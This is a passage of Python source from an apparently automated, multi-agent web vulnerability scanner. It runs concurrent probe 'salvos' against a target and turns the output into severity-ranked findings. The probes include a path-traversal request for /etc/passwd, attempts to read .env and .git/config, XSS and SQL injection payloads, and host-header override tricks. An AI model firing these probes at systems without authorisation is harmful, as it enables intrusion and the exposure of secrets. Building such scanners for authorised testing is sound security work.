                r"Jetty\(|gunicorn/[0-9]|PHP/[0-9])"), "info", "server banner disclosed"),
    (re.compile(r"\.git/|\.svn/"), "high", "version control metadata reachable"),
)

#: An evaluated arithmetic payload is the proof of template injection.
SSTI_PROOF_RE = re.compile(r"\b49\b")
SSTI_INPUT_RE = re.compile(r"7\s*\*\s*7")


@dataclass(frozen=True)
class Finding:
    """One piece of evidence about the target."""

    severity: str
    note: str
    evidence: str

    def to_dict(self) -> dict[str, Any]:
        return {
            "severity": self.severity,
            "note": self.note,
            "evidence": self.evidence,
        }


def analyze_output(
    command: str, label: str, output: str, exit_code: int | None = None
) -> list[Finding]:
    """Return the findings a command's output supports."""

    text = output or ""
    findings: list[Finding] = []

    status_match = STATUS_RE.search(text)
    status = int(status_match.group(1)) if status_match else None
    if status == 200 and SENSITIVE_LABEL_RE.search(label):
        findings.append(
            Finding("high", f"200 at {label}", status_match.group(0) if status_match else "")
        )

    for pattern, severity, note in FINDING_RULES:
        match = pattern.search(text)
        if not match:
            continue
        line = next(
            (candidate for candidate in text.splitlines() if pattern.search(candidate)),
            match.group(0),
        )
        findings.append(Finding(severity, note, line.strip()[:200]))

    if SSTI_PROOF_RE.search(text) and SSTI_INPUT_RE.search(command):
        findings.append(
            Finding("high", "template expression evaluated", f"{command[:80]} -> 49")
        )

    return findings



# -- running the mission -------------------------------------------------


def _counters(commands: list[SalvoCommand]) -> dict[str, dict[str, int]]:
    counters: dict[str, dict[str, int]] = {}
    for command in commands:
        counters.setdefault(
            command.agent,
            {"total": 0, "ok": 0, "failed": 0, "slow": 0, "skipped": 0, "cancelled": 0},
        )
        counters[command.agent]["total"] += 1
    return counters


def _summarize_agent(
    agent: str,
    counters: dict[str, int],
    findings: list[dict[str, Any]],
) -> str:
    """One paragraph per specialist, built from what actually happened."""

    total = counters.get("total", 0)
    ok = counters.get("ok", 0)
    failed = counters.get("failed", 0)
    slow = counters.get("slow", 0)
    skipped = counters.get("skipped", 0)
    cancelled = counters.get("cancelled", 0)
    mine = [finding for finding in findings if finding.get("agent") == agent]
    headline = ""
    if mine:
        order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        ranked = sorted(mine, key=lambda item: order.get(str(item.get("severity")), 5))
        headline = "; ".join(
            f"[{item['severity']}] {item['note']} ({str(item.get('evidence', ''))[:80]})"
            for item in ranked[:3]
        )
    summary = f"{agent} fired {total} commands: {ok} ok, {failed} failed."
    if slow:
        summary += f" {slow} timed out against the target (request sent, no answer)."
    if skipped:
        summary += f" {skipped} skipped as already run."
    if cancelled:
        summary += f" {cancelled} stopped on the operator's order."
    if mine:
        summary += f" {len(mine)} finding(s), lead: {headline}."
    else:
        summary += " No finding met the evidence bar."
    return summary


@dataclass
class SalvoRunner:
    """Runs a mission's command list on bounded concurrent lanes."""

    settings: Settings = field(default_factory=get_settings)
    bus: EventBus = field(default_factory=get_bus)


    async def run(
        self,
        commands: list[SalvoCommand],
        *,
        task_id: str,
        scope: str = "",
        executor: Any | None = None,
        dedup: Any | None = None,
        stop_event: Optional[asyncio.Event] = None,
        on_progress: Optional[
            Callable[[int, int, dict[str, dict[str, int]]], None]
        ] = None,
        on_agent_done: Optional[Callable[[str, str], None]] = None,
    ) -> SalvoResult:
        """Run every command and return what the mission established.

        ``stop_event`` is the operator's STOP OP signal.  When it is set the
        salvo starts no further commands and returns what it has already
        gathered, so a stop takes effect within one command rather than at
        the end of the mission.
        """

        from ..executor import get_executor
        from .dedup import get_dedup

        executor = executor or get_executor()
        dedup = dedup or get_dedup()

        started = time.monotonic()
        total = len(commands)
        counters = _counters(commands)
        findings: list[dict[str, Any]] = []
        seen_findings: set[tuple[str, str]] = set()
        done = 0
        finding_limit = 250

        phases: dict[str, set[str]] = {}
        for command in commands:
            phases.setdefault(command.agent, set()).add(command.phase)

        for agent, stats in counters.items():
            self.bus.publish(
                "agent.start",
                {
                    "agent": agent,
                    "objective": (
                        f"salvo: {stats['total']} commands "
                        f"({', '.join(sorted(phases.get(agent, set())))})"
                    ),
                },
                task_id=task_id,
                agent=agent,
            )

        semaphore = asyncio.Semaphore(max(1, self.settings.salvo_concurrency))
        lock = asyncio.Lock()
        #: The operator's stop signal.  The salvo checks it before every
        #: command, so a STOP OP takes effect within one command rather than
        #: at the end of the mission.
        stopped = False

        async def one(command: SalvoCommand) -> None:
            nonlocal done, stopped
            async with semaphore:
                if stop_event is not None and stop_event.is_set():
                    # The operator stopped the mission.  Do not start another
                    # command; wind the salvo down.
                    async with lock:
                        stopped = True
                    return

                # The registry is consulted *before* the command runs.  It was
                # only written to, so a command that two specialists both
                # asked for was fired twice and the mission repeated itself.
                #
                # The lookup is a *claim*, not a peek: the key is held for the
                # duration of the command, so two lanes that pick the same
                # command in the same instant cannot both fire it.
                decision = await asyncio.to_thread(
                    dedup.claim, command.command, scope, task_id
                )
                if decision.duplicate:
                    await asyncio.to_thread(
                        dedup.note_duplicate,
                        command.command,
                        scope,
                        decision.operation_id,
                        task_id=task_id,
                    )
                    async with lock:
                        stats = counters[command.agent]
                        stats["skipped"] = stats.get("skipped", 0) + 1
                        done += 1
                        snapshot_done = done
                        snapshot = {
                            agent: dict(stats) for agent, stats in counters.items()
                        }
                    self.bus.publish(
                        "agent.dedup",
                        {
                            "command": command.command,
                            "key": decision.key,
                            "operation_id": decision.operation_id,
                            "reason": decision.reason,
                        },
                        task_id=task_id,
                        agent=command.agent,
                    )
                    every = max(1, self.settings.salvo_progress_every)
                    if on_progress is not None and (
                        snapshot_done % every == 0 or snapshot_done == total
                    ):
                        on_progress(snapshot_done, total, snapshot)
                    return

                result = await executor.run(
                    command.command,
                    task_id=task_id,
                    agent=command.agent,
                    timeout=self.settings.salvo_command_timeout,
                    idle_timeout=self.settings.salvo_idle_timeout,
                )
                try:
                    await asyncio.to_thread(
                        dedup.register,
                        command.command,
                        scope=scope,
                        task_id=task_id,
                        agent=command.agent,
                        output_preview=result.stdout[-4000:],
                        exit_code=result.exit_code,
                    )
                except Exception:  # pragma: no cover - registry is best effort
                    # The observation could not be recorded, so the claim has
                    # to be given back: otherwise the command would look like
                    # it was still running for the rest of the mission.
                    await asyncio.to_thread(
                        dedup.release, command.command, scope, task_id
                    )
                    raise
                found = analyze_output(
                    command.command, command.label, result.stdout, result.exit_code
                )
                fresh: list[dict[str, Any]] = []
                async with lock:
                    stats = counters[command.agent]
                    if result.ok:
                        stats["ok"] += 1
                    elif result.cancelled:
                        # The operator stopped this one.  It is not a failure
                        # of the target and it is not evidence either.
                        stats["cancelled"] = stats.get("cancelled", 0) + 1
                    elif result.slow:
                        # The tool reported its own timeout.  The request was
                        # made; the target did not answer in time.  Counting it
                        # as a failure overstated how much of the mission
                        # broke, so it has its own counter.
                        stats["slow"] = stats.get("slow", 0) + 1
                    else:
                        stats["failed"] += 1
                    done += 1
                    for finding in found:
                        key = (finding.severity, finding.note)
                        if key in seen_findings or len(findings) >= finding_limit:
                            continue
                        seen_findings.add(key)
                        record = {
                            "agent": command.agent,
                            "severity": finding.severity,
                            "note": finding.note,
                            "evidence": finding.evidence,
                            "command": command.command,
                        }
                        findings.append(record)
                        fresh.append(record)
                    snapshot_done = done
                    snapshot = {
                        agent: dict(stats) for agent, stats in counters.items()
                    }

                for record in fresh:
                    self.bus.publish(
                        "agent.finding",
                        {
                            "note": record["note"],
                            "severity": record["severity"],
                            "command": record["command"],
                            "evidence": record["evidence"],
                        },
                        task_id=task_id,
                        agent=command.agent,
                    )
                    await asyncio.to_thread(self._persist_finding, task_id, record)

                every = max(1, self.settings.salvo_progress_every)
                if on_progress is not None and (
                    snapshot_done % every == 0 or snapshot_done == total
                ):
                    on_progress(snapshot_done, total, snapshot)


        timed_out = False
        try:
            await asyncio.wait_for(
                asyncio.gather(*(one(command) for command in commands)),
                timeout=max(30.0, float(self.settings.salvo_time_budget)),
            )
        except asyncio.TimeoutError:
            timed_out = True

        # The stop may have arrived while the last lanes were running, in
        # which case no command ever saw the flag on its way in.
        if stop_event is not None and stop_event.is_set():
            stopped = True

        duration = time.monotonic() - started
        result = SalvoResult(
            total=total,
            completed=sum(stats["ok"] for stats in counters.values()),
            failed=sum(stats["failed"] for stats in counters.values()),
            slow=sum(stats.get("slow", 0) for stats in counters.values()),
            skipped=sum(stats.get("skipped", 0) for stats in counters.values()),
            cancelled=sum(stats.get("cancelled", 0) for stats in counters.values()),
            stopped=stopped,
            duration=duration,
            per_agent=counters,
            findings=findings,
        )
        if timed_out:
            # The salvo ran out of time.  The commands that never started
            # were not fired at all, so they are not failures of the target;
            # they are the mission's own budget running out.
            result.failed += max(
                0, total - (result.completed + result.failed + result.slow + result.skipped)
            )

        for agent, stats in counters.items():
            summary = _summarize_agent(agent, stats, findings)
            result.summaries[agent] = summary
            self.bus.publish(
                "agent.finish",
                {"summary": summary, "rounds": stats["total"]},
                task_id=task_id,
                agent=agent,
            )
            await asyncio.to_thread(self._persist_summary, task_id, agent, summary)
            if on_agent_done is not None:
                on_agent_done(agent, summary)

        return result

    @staticmethod
    def _persist_finding(task_id: str, record: dict[str, Any]) -> None:
        try:
            with session_scope() as session:
                session.add(
                    AgentLog(
                        task_id=task_id,
                        agent=str(record.get("agent", "system")),
                        level=str(record.get("severity", "info")),
                        message=(
                            f"{record.get('note', '')} - evidence: "
                            f"{record.get('evidence', '')}"
                        ),
                    )
                )
        except Exception:  # pragma: no cover - the console is the record
            pass

    @staticmethod
    def _persist_summary(task_id: str, agent: str, summary: str) -> None:
        try:
            with session_scope() as session:
                session.add(
                    AgentLog(task_id=task_id, agent=agent, level="info", message=summary)
                )
        except Exception:  # pragma: no cover - the console is the record
            pass



def _http_meta(url: str, host: str):
    """VULN: the HTTP surface itself - methods, headers and fingerprints."""

    for method in ("OPTIONS", "TRACE", "PUT", "DELETE", "PATCH"):
        yield SalvoCommand(
            "VULN", "http", probe(url, method=method, data="anon15=1"),
            f"http method {method}",
        )
    header_probes = (
        ("Host: localhost", "host header localhost"),
        (f"Host: {host}", "host header pinned"),
        ("X-Forwarded-Host: example.com", "forwarded host override"),
        ("X-Original-URL: /admin", "path override header"),
        ("X-Rewrite-URL: /admin", "rewrite override header"),
        ("Range: bytes=0-20", "range request"),
        ("Accept: application/json", "json content negotiation"),
        ("X-Requested-With: XMLHttpRequest", "ajax marker"),
        ("Origin: https://example.com", "cross-origin request"),
        ("Referer: https://example.com/", "external referer"),
        ("Cookie: PHPSESSID=anon15", "anonymous session cookie"),
        ("Cache-Control: no-cache", "cache bypass"),
        ("If-None-Match: *", "conditional request"),
        ("Transfer-Encoding: chunked", "chunked transfer"),
    )
    for header, label in header_probes:
        yield SalvoCommand(
            "VULN", "http", probe(url, headers=(header,)), f"header probe: {label}"
        )
    yield SalvoCommand("VULN", "http", f"curl -sS -I --max-time 15 {_q(url)}", "head request")
    yield SalvoCommand(
        "VULN", "http", f"curl -sS -k -I --max-time 15 {_q(url)}", "head request",
    )
    yield SalvoCommand(
        "VULN", "http", f"curl -sS --http1.0 -I --max-time 15 {_q(url)}", "http/1.0 request"
    )
    yield SalvoCommand(
        "VULN", "http", f"curl -sS --compressed -I --max-time 15 {_q(url)}", "compressed request"
    )
    yield SalvoCommand(
        "VULN", "http",
        f"curl -sS --path-as-is -i --max-time 15 {_q(url + '/../etc/passwd')}",
        "path-as-is traversal",
    )
    yield SalvoCommand("VULN", "http", f"whatweb --no-color --quiet {_q(url)}", "technology fingerprint")
    yield SalvoCommand("VULN", "http", f"wafw00f -a {_q(url)}", "waf fingerprint")
    yield SalvoCommand(
        "VULN", "http", f"timeout 30 traceroute -n -m 8 {_q(host)}", "network path"
    )
    yield SalvoCommand(
        "VULN", "http",
        f"timeout 40 nmap -Pn -n --host-timeout 30s -p 80,443,8080 "
        f"--script http-headers,http-title {host}",
        "http script scan",
    )
    yield SalvoCommand(
        "VULN", "http",
        f"timeout 60 nikto -nointeractive -maxtime 45s -host {_q(url)}",
        "nikto web server scan",
    )


def _coding_extra(url: str):
    """CODING: auditing programs that are cheap to run and rich in evidence."""

    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "for path in ('/admin', '/api', '/api/v1', '/login'):\n"
        "    request = urllib.request.Request(base + path, method='OPTIONS')\n"
        "    try:\n"
        "        with urllib.request.urlopen(request, timeout=4) as response:\n"
        "            print(path, response.status, dict(response.headers))\n"
        "    except Exception as exc:\n"
        "        print(path, 'failed:', exc)\n"
        "PY",
        "http method matrix",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "request = urllib.request.Request(base + '/api', method='GET')\n"
        "request.add_header('Origin', 'https://example.com')\n"
        "try:\n"
        "    with urllib.request.urlopen(request, timeout=5) as response:\n"
        "        allow = response.headers.get('access-control-allow-origin')\n"
        "        print('allow-origin', allow)\n"
        "        print('allow-credentials', response.headers.get('access-control-allow-credentials'))\n"
        "        if allow in ('*', 'https://example.com'):\n"
        "            print('cors: reflective or wildcard origin')\n"
        "except Exception as exc:\n"
        "    print('cors probe failed:', exc)\n"
        "PY",
        "cors policy audit",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "request = urllib.request.Request(base + '/', method='GET')\n"
        "try:\n"
        "    with urllib.request.urlopen(request, timeout=5) as response:\n"
        "        for name, value in response.headers.items():\n"
        "            if name.lower() == 'set-cookie':\n"
        "                lowered = value.lower()\n"
        "                flags = [flag for flag in ('httponly', 'secure', 'samesite') if flag in lowered]\n"
        "                print('cookie', value.split(';')[0], 'flags:', flags or 'NONE')\n"
        "except Exception as exc:\n"
        "    print('cookie audit failed:', exc)\n"
        "PY",
        "session cookie flag audit",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "paths = ['/backup.zip', '/backup.sql', '/db.sql', '/dump.sql', '/www.zip', '/.env', '/.git/config']\n"
        "for path in paths:\n"
        "    try:\n"
        "        with urllib.request.urlopen(base + path, timeout=4) as response:\n"
        "            body = response.read(256)\n"
        "            print('HIT', path, response.status, len(body), body[:60])\n"
        "    except Exception as exc:\n"
        "        print('miss', path, getattr(exc, 'code', type(exc).__name__))\n"
        "PY",
        "backup and metadata brute",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.parse\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "payloads = ['<script>alert(1)</script>', '\"><svg onload=alert(1)>']\n"
        "for path in ('/?q=', '/search?q=', '/?s='):\n"
        "    for payload in payloads:\n"
        "        try:\n"
        "            with urllib.request.urlopen(base + path + urllib.parse.quote(payload), timeout=4) as response:\n"
        "                body = response.read(20000).decode('utf-8', 'replace')\n"
        "                if payload in body:\n"
        "                    print('REFLECTED', path, payload)\n"
        "        except Exception as exc:\n"
        "            print('miss', path, getattr(exc, 'code', type(exc).__name__))\n"
        "PY",
        "reflection scanner",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.parse\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "needles = ['SQL syntax', 'mysqli_', 'PostgreSQL', 'ORA-', 'unclosed quotation', 'SQLite']\n"
        "for parameter in ('id', 'page', 'user', 'search'):\n"
        "    for payload in (\"'\", \"1' OR '1'='1\", \"1 UNION SELECT NULL--\"):\n"
        "        target = base + '/?' + parameter + '=' + urllib.parse.quote(payload)\n"
        "        try:\n"
        "            with urllib.request.urlopen(target, timeout=4) as response:\n"
        "                body = response.read(20000).decode('utf-8', 'replace')\n"
        "                hits = [needle for needle in needles if needle.lower() in body.lower()]\n"
        "                if hits:\n"
        "                    print('SQL-ERROR', parameter, payload, hits)\n"
        "        except Exception as exc:\n"
        "            print('miss', parameter, getattr(exc, 'code', type(exc).__name__))\n"
        "PY",
        "sql error scanner",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "for header, value in (('X-Forwarded-Host', 'example.com'), ('X-Original-URL', '/admin'), ('X-Rewrite-URL', '/admin')):\n"
        "    request = urllib.request.Request(base + '/', method='GET')\n"
        "    request.add_header(header, value)\n"
        "    try:\n"
        "        with urllib.request.urlopen(request, timeout=4) as response:\n"
        "            print(header, value, response.status, len(response.read(512)))\n"
        "    except Exception as exc:\n"
        "        print(header, value, 'failed:', exc)\n"
        "PY",
        "host header injection probe",
    )

